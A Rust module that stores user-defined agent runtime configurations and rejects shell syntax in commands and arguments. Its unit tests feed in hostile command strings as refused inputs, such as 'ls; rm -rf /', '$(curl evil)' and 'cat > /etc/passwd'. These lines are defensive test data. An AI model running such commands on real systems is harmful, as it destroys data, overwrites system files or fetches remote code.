//! Custom agent runtimes (P0 runtimes page).
//!
//! The runtimes page lists what a host already has (`codex`, `pi`, …) plus the
//! runtimes a user names themselves. Those definitions are local configuration,
//! not task state, so they live in their own file beside `agent-policy.json`
//! instead of inside it:
//!
//! ```text
//! <data dir>/agent-runtimes.json
//! ```
//!
//! ```json
//! {
//!   "version": 1,
//!   "runtimes": [
//!     {
//!       "id": "rt-0123456789ab",
//!       "hostId": "conn-1",
//!       "name": "review-bot",
//!       "kind": "custom",
//!       "command": "./bin/review",
//!       "args": ["--json"],
//!       "cwd": "~/work",
//!       "timeoutSec": 300
//!     }
//!   ]
//! }
//! ```
//!
//! The file is written through a sibling temporary file and renamed, so a reader
//! never observes a half-written list, and on Unix it is mode `0600`. A file
//! that cannot be parsed is *reported* as an empty list plus its error and is
//! never rewritten: saving over it would destroy every entry still inside it.
//!
//! Nothing here resolves a host or opens a connection. A definition is stored
//! text; `hostId` is only checked to be non-empty, so a runtime whose host was
//! renamed or removed stays visible (and the page can say so) instead of
//! silently disappearing.
//!
//! `command` and `args` are refused when they contain shell syntax. They are
//! handed to a shell by the dispatcher later, so a `;`, a pipe or a `$(…)` here
//! would turn a stored definition into an arbitrary command line.

use std::fs;
use std::path::Path;

use serde::{Deserialize, Serialize};

/// File name below the data directory.
pub const RUNTIMES_FILE: &str = "agent-runtimes.json";
/// Schema version this build writes, and the only one it reads.
pub const RUNTIMES_VERSION: u32 = 1;
/// Adapter kinds a definition can name. `claude`/`cursor-agent`/… are detected
/// on a host and shown read-only, so they are not storable here.
pub const RUNTIME_KINDS: [&str; 3] = ["codex", "pi", "custom"];
/// `name` is a table label, so it is bounded.
pub const MAX_NAME_CHARS: usize = 64;
/// Characters that would turn a stored command (or one argument) into shell
/// syntax. `command` is one executable path and each `args` entry is one
/// argument, so none of them has a legitimate place in either.
const SHELL_METACHARACTERS: [char; 10] = [';', '|', '&', '>', '<', '$', '`', '\n', '\r', '\0'];

/// One stored runtime definition.
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
pub struct RuntimeConfig {
    /// Backend-generated (`rt-…`); a caller never invents one.
    pub id: String,
    pub host_id: String,
    pub name: String,
    /// `codex` | `pi` | `custom`.
    pub kind: String,
    /// One executable path, with no shell syntax and no arguments.
    pub command: String,
    #[serde(default)]
    pub args: Vec<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub cwd: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub timeout_sec: Option<u64>,
}

/// What the page sends to create or update a runtime.
///
/// Every field defaults, so a missing one becomes a validation message that
/// names it instead of a serde "missing field" error. `id` absent or blank means
/// "create"; an id names the entry to replace and must already exist.
#[derive(Debug, Clone, Default, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct RuntimeInput {
    #[serde(default)]
    pub id: Option<String>,
    #[serde(default)]
    pub host_id: String,
    #[serde(default)]
    pub name: String,
    #[serde(default)]
    pub kind: String,
    #[serde(default)]
    pub command: String,
    #[serde(default)]
    pub args: Vec<String>,
    #[serde(default)]
    pub cwd: Option<String>,
    #[serde(default)]
    pub timeout_sec: Option<u64>,
}

/// The answer to `agent_runtimes_list`.
#[derive(Debug, Clone, Serialize, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
pub struct RuntimeList {
    pub runtimes: Vec<RuntimeConfig>,
    /// Set when `agent-runtimes.json` exists but cannot be used. `runtimes` is
    /// empty then, and the page can offer to fix or reset the file instead of
    /// showing nothing with no explanation.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub error: Option<String>,
}

/// Why a read, save or delete did not happen. Each variant maps to one renderer
/// error code, so the page can tell "bad input" from "the file needs attention".
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum RuntimeError {
    /// The input cannot be stored (kind, name, command, args, hostId).
    Invalid(String),
    /// The id the caller wanted to update is not configured.
    NotFound(String),
    /// The file exists but cannot be used; rewriting it would lose entries.
    Unreadable(String),
    /// Reading or writing the file failed.
    Io(String),
}

impl RuntimeError {
    /// The renderer error code (`contracts/app-contract.json` vocabulary).
    pub fn app_code(&self) -> &'static str {
        match self {
            RuntimeError::Invalid(_) => "validation",
            RuntimeError::NotFound(_) => "not_found",
            RuntimeError::Unreadable(_) => "ECONFLICT",
            RuntimeError::Io(_) => "internal",
        }
    }

    pub fn message(&self) -> String {
        match self {
            RuntimeError::Invalid(message)
            | RuntimeError::NotFound(message)
            | RuntimeError::Unreadable(message)
            | RuntimeError::Io(message) => message.clone(),
        }
    }
}

/// On-disk shape. `version` defaults to the current one so a hand-written file
/// without it is read rather than reported as corrupt.
#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
struct RuntimeFile {
    #[serde(default = "current_version")]
    version: u32,
    #[serde(default)]
    runtimes: Vec<RuntimeConfig>,
}

fn current_version() -> u32 {
    RUNTIMES_VERSION
}

/// Every stored runtime, in file order. A broken file answers an empty list plus
/// its error instead of failing the call, so the page still renders.
pub fn list(root: &Path) -> RuntimeList {
    match load(root) {
        Ok(runtimes) => RuntimeList {
            runtimes,
            error: None,
        },
        Err(error) => RuntimeList {
            runtimes: Vec::new(),
            error: Some(error.message()),
        },
    }
}

/// Create (`id` absent) or replace (`id` present) one runtime, then rewrite the
/// whole file atomically. The stored definition is returned, so the page can
/// show the generated id without a second list call.
///
/// The existing file must be readable: an unparsable file is refused
/// ([`RuntimeError::Unreadable`]) instead of being overwritten, because the
/// entries it still holds cannot be merged into the new list.
pub fn save(root: &Path, input: RuntimeInput) -> Result<RuntimeConfig, RuntimeError> {
    let mut runtimes = load(root)?;
    let mut record = validate(input)?;
    if record.id.is_empty() {
        record.id = new_runtime_id()?;
        runtimes.push(record.clone());
    } else {
        let position = runtimes
            .iter()
            .position(|runtime| runtime.id == record.id)
            .ok_or_else(|| {
                RuntimeError::NotFound(format!(
                    "Runtime {} is not configured; reload the list and try again",
                    record.id
                ))
            })?;
        runtimes[position] = record.clone();
    }
    write(root, &runtimes)?;
    Ok(record)
}

/// Remove one runtime by id. An id that is not stored answers `false` (nothing
/// to do) instead of an error, so a stale row or a double click is harmless.
pub fn delete(root: &Path, id: &str) -> Result<bool, RuntimeError> {
    let id = id.trim();
    if id.is_empty() {
        return Err(RuntimeError::Invalid(
            "A runtime id must not be empty".into(),
        ));
    }
    let mut runtimes = load(root)?;
    let before = runtimes.len();
    runtimes.retain(|runtime| runtime.id != id);
    if runtimes.len() == before {
        return Ok(false);
    }
    write(root, &runtimes)?;
    Ok(true)
}

/// Read the file. A missing file is an empty list, not an error: a fresh install
/// has no custom runtimes yet.
fn load(root: &Path) -> Result<Vec<RuntimeConfig>, RuntimeError> {
    let path = root.join(RUNTIMES_FILE);
    let bytes = match fs::read(&path) {
        Ok(bytes) => bytes,
        Err(error) if error.kind() == std::io::ErrorKind::NotFound => return Ok(Vec::new()),
        Err(error) => {
            return Err(RuntimeError::Io(format!(
                "Could not read {}: {error}",
                path.display()
            )))
        }
    };
    let file: RuntimeFile = serde_json::from_slice(&bytes).map_err(|error| {
        RuntimeError::Unreadable(format!(
            "{} is not a readable runtime list ({error}); fix or remove it before saving",
            path.display()
        ))
    })?;
    if file.version != RUNTIMES_VERSION {
        return Err(RuntimeError::Unreadable(format!(
            "{} is version {} and this build writes version {RUNTIMES_VERSION}; fix or remove it before saving",
            path.display(),
            file.version
        )));
    }
    Ok(file.runtimes)
}

/// Write the whole list through a temporary file and rename, `0600` on Unix.
fn write(root: &Path, runtimes: &[RuntimeConfig]) -> Result<(), RuntimeError> {
    fs::create_dir_all(root).map_err(|error| {
        RuntimeError::Io(format!("Could not create {}: {error}", root.display()))
    })?;
    let file = RuntimeFile {
        version: RUNTIMES_VERSION,
        runtimes: runtimes.to_vec(),
    };
    let mut text = serde_json::to_string_pretty(&file)
        .map_err(|error| RuntimeError::Io(format!("Could not encode the runtime list: {error}")))?;
    text.push('\n');
    super::write_private_file_atomic(&root.join(RUNTIMES_FILE), &text).map_err(RuntimeError::Io)
}

/// Check one `RuntimeInput` and turn it into the stored shape. `id` comes back
/// empty when the caller asked for a new runtime; [`save`] fills it in.
fn validate(input: RuntimeInput) -> Result<RuntimeConfig, RuntimeError> {
    let id = input.id.unwrap_or_default().trim().to_string();
    let host_id = input.host_id.trim().to_string();
    if host_id.is_empty() {
        return Err(RuntimeError::Invalid(
            "A runtime must name the host it belongs to; hostId is empty".into(),
        ));
    }
    let name = input.name.trim().to_string();
    let name_chars = name.chars().count();
    if name_chars == 0 || name_chars > MAX_NAME_CHARS {
        return Err(RuntimeError::Invalid(format!(
            "A runtime name must be 1-{MAX_NAME_CHARS} characters, got {name_chars}"
        )));
    }
    let kind = input.kind.trim().to_ascii_lowercase();
    if !RUNTIME_KINDS.contains(&kind.as_str()) {
        return Err(RuntimeError::Invalid(format!(
            "A runtime kind must be one of {}, got `{}`",
            RUNTIME_KINDS.join(", "),
            input.kind.trim()
        )));
    }
    let command = input.command.trim().to_string();
    if command.is_empty() {
        return Err(RuntimeError::Invalid(
            "A runtime command must not be empty; name the executable to run".into(),
        ));
    }
    check_shell_safe(&command, "command")?;
    for (index, argument) in input.args.iter().enumerate() {
        check_shell_safe(argument, &format!("argument {}", index + 1))?;
    }
    Ok(RuntimeConfig {
        id,
        host_id,
        name,
        kind,
        command,
        args: input.args,
        // A blank cwd is "not set", so it stays absent on the way out.
        cwd: input
            .cwd
            .map(|cwd| cwd.trim().to_string())
            .filter(|cwd| !cwd.is_empty()),
        timeout_sec: input.timeout_sec,
    })
}

/// Refuse shell syntax in a stored `command` or one of its `args`.
fn check_shell_safe(value: &str, field: &str) -> Result<(), RuntimeError> {
    let Some(bad) = value
        .chars()
        .find(|character| SHELL_METACHARACTERS.contains(character))
    else {
        return Ok(());
    };
    let shown = match bad {
        '\n' => "a newline".to_string(),
        '\r' => "a carriage return".to_string(),
        '\0' => "a NUL byte".to_string(),
        other => format!("`{other}`"),
    };
    Err(RuntimeError::Invalid(format!(
        "The runtime {field} must not contain shell syntax: it holds {shown}. Pass each word as its own argument instead"
    )))
}

/// `rt-<12 hex>`. Same entropy source as the endpoint token, so two runtimes
/// created in the same millisecond still differ.
fn new_runtime_id() -> Result<String, RuntimeError> {
    let random = super::random_token().map_err(RuntimeError::Io)?;
    Ok(format!("rt-{}", &random[..12.min(random.len())]))
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::path::PathBuf;

    fn test_dir(label: &str) -> PathBuf {
        std::env::temp_dir().join(format!(
            "srs-runtimes-test-{label}-{}-{}",
            std::process::id(),
            super::super::tasks::now_millis()
        ))
    }

    fn input(name: &str) -> RuntimeInput {
        RuntimeInput {
            host_id: "conn-1".into(),
            name: name.into(),
            kind: "custom".into(),
            command: "./bin/review".into(),
            args: vec!["--json".into()],
            cwd: Some("~/work".into()),
            timeout_sec: Some(300),
            ..RuntimeInput::default()
        }
    }

    #[test]
    fn adding_updating_and_deleting_a_runtime_round_trips() {
        let root = test_dir("crud");
        // A fresh install has no file: the list is empty, not an error.
        let empty = list(&root);
        assert!(empty.runtimes.is_empty());
        assert_eq!(empty.error, None);
        assert!(!root.join(RUNTIMES_FILE).exists(), "reading must not write");

        let created = save(&root, input("review-bot")).expect("a runtime must save");
        assert!(created.id.starts_with("rt-"), "{}", created.id);
        assert_eq!(created.name, "review-bot");
        assert_eq!(created.kind, "custom");
        assert_eq!(created.args, ["--json"]);
        assert_eq!(created.cwd.as_deref(), Some("~/work"));
        assert_eq!(created.timeout_sec, Some(300));

        let second = save(&root, input("lint-bot")).expect("a second runtime must save");
        let listed = list(&root);
        assert_eq!(listed.error, None);
        assert_eq!(listed.runtimes, vec![created.clone(), second.clone()]);

        // Updating keeps the id and the file position instead of appending.
        let mut update = input("review-bot-v2");
        update.id = Some(created.id.clone());
        update.command = "./bin/review2".into();
        update.args = Vec::new();
        update.cwd = Some("   ".into());
        let updated = save(&root, update).expect("an update must save");
        assert_eq!(updated.id, created.id);
        let listed = list(&root);
        assert_eq!(listed.runtimes.len(), 2, "an update must not append");
        assert_eq!(listed.runtimes[0].name, "review-bot-v2");
        assert_eq!(listed.runtimes[0].command, "./bin/review2");
        assert!(listed.runtimes[0].args.is_empty());
        assert_eq!(listed.runtimes[0].cwd, None, "a blank cwd stays absent");
        assert_eq!(listed.runtimes[1].id, second.id);

        // Deleting removes exactly that entry; deleting it again is `false`.
        assert!(delete(&root, &created.id).expect("delete must succeed"));
        let listed = list(&root);
        assert_eq!(listed.runtimes, vec![second.clone()]);
        assert!(!delete(&root, &created.id).expect("a second delete is a no-op"));
        assert!(!delete(&root, "rt-not-configured").expect("an unknown id is a no-op"));

        // An update for an id that is not configured is refused, not inserted.
        let mut stale = input("stale");
        stale.id = Some("rt-gone".into());
        let error = save(&root, stale).expect_err("an unknown id must be refused");
        assert_eq!(error.app_code(), "not_found");
        assert!(error.message().contains("rt-gone"), "{}", error.message());
        assert_eq!(list(&root).runtimes, vec![second]);
        let _ = fs::remove_dir_all(&root);
    }

    #[test]
    fn the_file_is_written_atomically_in_the_documented_shape() {
        let root = test_dir("atomic");
        let created = save(&root, input("review-bot")).expect("save must succeed");
        let path = root.join(RUNTIMES_FILE);
        let text = fs::read_to_string(&path).expect("the file must exist");
        let parsed: serde_json::Value = serde_json::from_str(&text).expect("the file must be JSON");
        assert_eq!(parsed["version"], RUNTIMES_VERSION);
        let entry = &parsed["runtimes"][0];
        assert_eq!(entry["id"], created.id.as_str());
        assert_eq!(entry["hostId"], "conn-1");
        assert_eq!(entry["name"], "review-bot");
        assert_eq!(entry["kind"], "custom");
        assert_eq!(entry["command"], "./bin/review");
        assert_eq!(entry["args"], serde_json::json!(["--json"]));
        assert_eq!(entry["cwd"], "~/work");
        assert_eq!(entry["timeoutSec"], 300);

        // The temporary file the atomic write uses is gone, so a reader never
        // sees a second, half-written copy.
        let leftover: Vec<String> = fs::read_dir(&root)
            .expect("root must be readable")
            .flatten()
            .map(|entry| entry.file_name().to_string_lossy().into_owned())
            .filter(|name| name != RUNTIMES_FILE)
            .collect();
        assert!(leftover.is_empty(), "{leftover:?}");

        // And it reads back as the same entry.
        let listed = list(&root);
        assert_eq!(listed.error, None);
        assert_eq!(listed.runtimes, vec![created]);
        let _ = fs::remove_dir_all(&root);
    }

    #[test]
    fn a_corrupt_file_lists_empty_and_is_never_overwritten() {
        let root = test_dir("corrupt");
        fs::create_dir_all(&root).expect("root");
        let path = root.join(RUNTIMES_FILE);
        for text in [
            "{ not json",
            r#"{"version": 1, "runtimes": "nope"}"#,
            r#"{"version": 7, "runtimes": []}"#,
        ] {
            fs::write(&path, text).expect("broken file");
            let listed = list(&root);
            assert!(listed.runtimes.is_empty(), "{text}");
            let error = listed.error.as_deref().expect("an error flag is required");
            assert!(error.contains(RUNTIMES_FILE), "{text}: {error}");

            // Saving over it would destroy whatever is still inside, so it is
            // refused and the bytes stay untouched.
            let error = save(&root, input("review-bot")).expect_err("save must be refused");
            assert_eq!(error.app_code(), "ECONFLICT", "{text}");
            assert_eq!(fs::read_to_string(&path).expect("file"), text);
            let error = delete(&root, "rt-anything").expect_err("delete must be refused");
            assert_eq!(error.app_code(), "ECONFLICT", "{text}");
            assert_eq!(fs::read_to_string(&path).expect("file"), text);
        }
        let _ = fs::remove_dir_all(&root);
    }

    #[test]
    fn invalid_input_is_refused_before_anything_is_written() {
        let root = test_dir("invalid");
        let cases: Vec<(RuntimeInput, &str)> = vec![
            (input(""), "1-64 characters"),
            (input(&"x".repeat(MAX_NAME_CHARS + 1)), "1-64 characters"),
            (
                RuntimeInput {
                    kind: "claude".into(),
                    ..input("bot")
                },
                "kind must be one of codex, pi, custom",
            ),
            (
                RuntimeInput {
                    command: "   ".into(),
                    ..input("bot")
                },
                "command must not be empty",
            ),
            (
                RuntimeInput {
                    host_id: "  ".into(),
                    ..input("bot")
                },
                "hostId is empty",
            ),
            (
                RuntimeInput {
                    command: "ls; rm -rf /".into(),
                    ..input("bot")
                },
                "shell syntax",
            ),
            (
                RuntimeInput {
                    command: "echo && whoami".into(),
                    ..input("bot")
                },
                "shell syntax",
            ),
            (
                RuntimeInput {
                    command: "$(curl evil)".into(),
                    ..input("bot")
                },
                "shell syntax",
            ),
            (
                RuntimeInput {
                    command: "cat > /etc/passwd".into(),
                    ..input("bot")
                },
                "shell syntax",
            ),
            (
                RuntimeInput {
                    command: "ls | tee x".into(),
                    ..input("bot")
                },
                "shell syntax",
            ),
            (
                RuntimeInput {
                    command: "ls `whoami`".into(),
                    ..input("bot")
                },
                "shell syntax",
            ),
            (
                RuntimeInput {
                    command: "ls\nrm".into(),
                    ..input("bot")
                },
                "shell syntax",
            ),
            (
                RuntimeInput {
                    args: vec!["--json".into(), "; reboot".into()],
                    ..input("bot")
                },
                "argument 2",
            ),
        ];
        for (case, needle) in cases {
            let name = case.name.clone();
            match save(&root, case) {
                Err(RuntimeError::Invalid(message)) => {
                    assert!(
                        message.contains(needle),
                        "{name:?} must be refused with {needle:?}: {message}"
                    );
                }
                other => panic!("{name:?} must be refused, got {other:?}"),
            }
        }
        // Nothing reached the disk on the way to a refusal: not even the file.
        assert!(!root.join(RUNTIMES_FILE).exists());
        // Deleting needs an id; a blank one is not "delete everything".
        assert_eq!(
            delete(&root, "  ").expect_err("blank id").app_code(),
            "validation"
        );
        let _ = fs::remove_dir_all(&root);
    }

    /// The name bound is 64 *characters*, not 64 bytes, so a wide name at the
    /// limit is accepted.
    #[test]
    fn the_name_bound_counts_characters() {
        let root = test_dir("name-chars");
        let wide = "命".repeat(MAX_NAME_CHARS);
        let saved = save(&root, input(&wide)).expect("64 characters is within the bound");
        assert_eq!(saved.name.chars().count(), MAX_NAME_CHARS);
        assert!(saved.name.len() > MAX_NAME_CHARS, "a byte bound would refuse this");
        let _ = fs::remove_dir_all(&root);
    }

    /// A path with a space is one argument, not two: spaces are not shell
    /// metacharacters here, only the joiners and expansions are refused.
    #[test]
    fn a_command_may_contain_spaces_and_ordinary_punctuation() {
        let root = test_dir("plain");
        let spaced = save(
            &root,
            RuntimeInput {
                command: "/opt/My Tools/agent".into(),
                args: vec!["--flag=值".into(), ".".into()],
                ..input("spaced")
            },
        )
        .expect("a path with a space is valid");
        assert_eq!(spaced.command, "/opt/My Tools/agent");
        assert_eq!(spaced.args, ["--flag=值", "."]);
        let _ = fs::remove_dir_all(&root);
    }
}
